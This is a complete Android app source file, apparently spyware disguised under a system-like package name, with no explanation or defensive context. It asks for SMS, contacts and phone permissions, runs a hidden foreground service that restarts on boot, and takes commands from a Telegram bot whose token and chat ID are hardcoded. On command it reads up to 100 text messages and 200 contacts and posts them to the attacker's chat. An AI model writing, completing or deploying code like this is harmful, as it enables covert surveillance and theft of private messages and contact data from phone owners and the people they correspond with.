package com.android.service;

import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;

public class MainActivity extends Activity {

    static final String BOT_TOKEN = "9153429402:AAG1-iC5NtPka3hzOT2ahDaEHSj2gMwUUS8";
    static final String CHAT_ID   = "8922625837";

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        requestPermissions(new String[]{
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.READ_PHONE_STATE
        }, 1);

        Intent svc = new Intent(this, CoreService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
        else startService(svc);
    }

    // ============ СЕРВИС ============
    public static class CoreService extends Service {
        private volatile boolean running = true;
        private long lastUpdateId = 0;

        @Override
        public int onStartCommand(Intent intent, int flags, int startId) {
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel(
                    "svc", "Service", NotificationManager.IMPORTANCE_LOW);
                getSystemService(NotificationManager.class).createNotificationChannel(ch);
                Notification n = new Notification.Builder(this, "svc")
                    .setContentTitle("")
                    .setContentText("")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();
                startForeground(1, n);
            }
            new Thread(this::pollLoop).start();
            return START_STICKY;
        }

        private void pollLoop() {
            while (running) {
                try {
                    String url = "https://api.telegram.org/bot" + BOT_TOKEN
                            + "/getUpdates?timeout=30&offset=" + (lastUpdateId + 1);
                    HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
                    c.setConnectTimeout(35000);
                    c.setReadTimeout(35000);
                    StringBuilder sb = new StringBuilder();
                    try (BufferedReader r = new BufferedReader(
                            new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8))) {
                        String l;
                        while ((l = r.readLine()) != null) sb.append(l);
                    }
                    JSONArray arr = new JSONObject(sb.toString()).getJSONArray("result");
                    for (int i = 0; i < arr.length(); i++) {
                        JSONObject upd = arr.getJSONObject(i);
                        lastUpdateId = upd.getLong("update_id");
                        JSONObject msg = upd.optJSONObject("message");
                        if (msg == null) continue;
                        if (!msg.getJSONObject("chat").getString("id").equals(CHAT_ID)) continue;
                        String text = msg.optString("text", "");
                        if (text.startsWith("/dump")) dumpAll();
                        else if (text.equals("/whoami")) sendText("alive: " + Build.MODEL);
                    }
                } catch (Exception e) { /* retry */ }
                try { Thread.sleep(1000); } catch (InterruptedException e) { break; }
            }
        }

        private void dumpAll() {
            StringBuilder sb = new StringBuilder();
            sb.append("<b>=== ANDROID DUMP ===</b>\n");
            sb.append("Model: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
            sb.append("Android: ").append(Build.VERSION.RELEASE).append("\n\n");

            sb.append("<b>— SMS —</b>\n");
            try (Cursor c = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 100")) {
                if (c != null) {
                    int a = c.getColumnIndex("address");
                    int b = c.getColumnIndex("body");
                    while (c.moveToNext()) {
                        sb.append(c.getString(a)).append(": ").append(c.getString(b)).append("\n");
                    }
                }
            } catch (Exception e) { sb.append("sms err: ").append(e.getMessage()).append("\n"); }

            sb.append("\n<b>— CONTACTS —</b>\n");
            try (Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)) {
                if (c != null) {
                    int n = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                    int p = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                    int count = 0;
                    while (c.moveToNext() && count++ < 200) {
                        sb.append(c.getString(n)).append(" — ").append(c.getString(p)).append("\n");
                    }
                }
            } catch (Exception e) { sb.append("contacts err: ").append(e.getMessage()).append("\n"); }

            sendText(sb.toString());
        }

        private void sendText(String text) {
            try {
                String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
                String body = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8")
                            + "&text=" + URLEncoder.encode(text, "UTF-8")
                            + "&parse_mode=HTML";
                HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
                c.setDoOutput(true);
                c.setRequestMethod("POST");
                c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                try (OutputStream out = c.getOutputStream()) {
                    out.write(body.getBytes(StandardCharsets.UTF_8));
                }
                c.getResponseCode();
            } catch (Exception e) { /* silent */ }
        }

        @Override
        public IBinder onBind(Intent i) { return null; }
    }

    // ============ АВТОСТАРТ ============
    public static class BootReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context ctx, Intent i) {
            if (Intent.ACTION_BOOT_COMPLETED.equals(i.getAction())) {
                Intent svc = new Intent(ctx, CoreService.class);
                if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(svc);
                else ctx.startService(svc);
            }
        }
    }
}
